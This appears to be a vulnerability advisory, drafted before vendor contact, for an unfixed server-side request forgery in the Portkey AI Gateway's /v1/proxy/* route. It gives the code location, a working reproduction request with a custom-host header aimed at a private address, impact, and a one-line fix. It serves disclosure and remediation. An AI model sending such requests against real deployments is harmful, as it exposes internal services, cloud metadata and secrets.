# Advisory — Unauthenticated SSRF in Portkey AI Gateway `/v1/proxy/*`

| | |
|---|---|
| Identifier | PTK-SSRF-01 |
| Product | Portkey AI Gateway (`@portkey-ai/gateway`) |
| Affected | 1.15.2, commit `669825cbe89ee51569918b8f78a9db486fd69dd4` |
| Fixed | not yet |
| Severity | Critical — CVSS 3.1 9.3 `AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:L/A:N` |
| CWE | CWE-918 Server-Side Request Forgery |

## Description

`src/index.ts:287` registers the generic proxy route without the request validator:

```ts
app.post('/v1/proxy/*', proxyHandler);
```

All other routes that can carry `x-portkey-custom-host` include `requestValidator`
(`src/index.ts:290`, and the 25 handler routes above it). `isValidCustomHost`
(`src/middlewares/requestValidator/index.ts:260`) is therefore never executed for
`/v1/proxy/*`, and `RequestContext.customHost`
(`src/handlers/services/requestContext.ts:127`) feeds the header straight into
`ProviderContext.getFullURL` (`src/handlers/services/providerContext.ts:97`).

The gateway then issues the request from inside its network and returns the upstream
response body to the caller. `TRUSTED_CUSTOM_HOSTS` is not consulted on this path either,
so operators cannot mitigate the issue by configuration.

## Reproduction

Gateway 1.15.2 started with `npx tsx src/start-server.ts --port=8787 --headless` and a
listener bound to a private, non-loopback address (`172.17.0.1:9009` here):

```
POST /v1/proxy/openai/chat/completions
content-type: application/json
x-portkey-provider: openai
x-portkey-custom-host: http://172.17.0.1:9009

{"model":"gpt-4o","messages":[{"role":"user","content":"PTK-SSRF-01"}]}
```

Response: `HTTP 200` with the internal service's body
`{"internal_secret":"INTERNAL-ONLY-MARKER","path":"/openai/chat/completions"}`; the
listener recorded the attacker's POST body as received from the gateway's network.

Control with the identical headers on a validated route:

```
POST /v1/chat/completions   ->   HTTP 400  {"status":"failure","message":"Invalid custom host"}
```

Full transcripts: `evidence/proxy-route-ssrf.txt`, `evidence/validated-route-control.txt`.
Scripts: `pocs/ssrf_proxy_route.sh`, `pocs/internal_listener.py`.

## Impact

Arbitrary HTTP requests from the gateway's network position against private and internal
services, with full response readback. Reaches cloud metadata endpoints, internal APIs and
admin panels on the deployment network. In the default self-hosted configuration (no
gateway auth) the route is unauthenticated; with auth enabled it is reachable by any
holder of a gateway key.

## Remediation

```ts
app.post('/v1/proxy/*', requestValidator, proxyHandler);
```

Additionally validate `customHost` at request construction time (inside `getFullURL`) rather
than only in middleware, so a newly added route cannot reintroduce the gap.

## Timeline

- 2026-12-06 — found and reproduced on 1.15.2 (`669825c`).
- 2026-12-06 — PoC verified live against a running gateway instance on `127.0.0.1:8787`;
  differential test confirmed SSRF on `/v1/proxy/*` and block on `/v1/*`.
- 2026-12-06 — advisory drafted; vendor not yet contacted.
